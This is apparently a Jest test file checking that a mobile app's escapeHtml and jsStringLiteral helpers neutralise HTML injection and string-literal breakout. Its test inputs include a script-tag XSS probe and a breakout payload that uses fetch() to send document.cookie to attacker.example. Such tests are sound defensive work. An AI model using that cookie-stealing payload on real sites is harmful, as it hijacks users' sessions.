import { escapeHtml, jsStringLiteral } from '../mobile_app/services/html-escape';

describe('escapeHtml', () => {
    it('is NOT the identity function for dangerous input', () => {
        expect(escapeHtml('<script>')).not.toBe('<script>');
    });

    it('encodes HTML metacharacters to entities', () => {
        expect(escapeHtml('&')).toBe('&amp;');
        expect(escapeHtml('<')).toBe('&lt;');
        expect(escapeHtml('>')).toBe('&gt;');
        expect(escapeHtml('"')).toBe('&quot;');
        expect(escapeHtml("'")).toBe('&#39;');
    });

    it('neutralizes a script-tag injection vector', () => {
        expect(escapeHtml('<script>alert(1)</script>'))
            .toBe('&lt;script&gt;alert(1)&lt;/script&gt;');
    });
});

describe('jsStringLiteral', () => {
    it('produces a quoted, self-contained JS string literal', () => {
        expect(jsStringLiteral('abc')).toBe('"abc"');
    });

    it('prevents breaking out of a JS string literal', () => {
        // A double quote in the raw value must be escaped, not close the literal.
        const out = jsStringLiteral('";fetch(\'https://attacker.example/?c=\'+document.cookie);//');
        expect(out.startsWith('"')).toBe(true);
        expect(out.endsWith('"')).toBe(true);
        // The embedded quote is escaped so it cannot terminate the literal early.
        expect(out).toContain('\\"');
        // Evaluating the literal yields exactly the original string (no code execution).
        expect(JSON.parse(out)).toBe('";fetch(\'https://attacker.example/?c=\'+document.cookie);//');
    });

    it('escapes </script> so it cannot terminate the script block', () => {
        expect(jsStringLiteral('</script>')).not.toContain('</script>');
    });
});
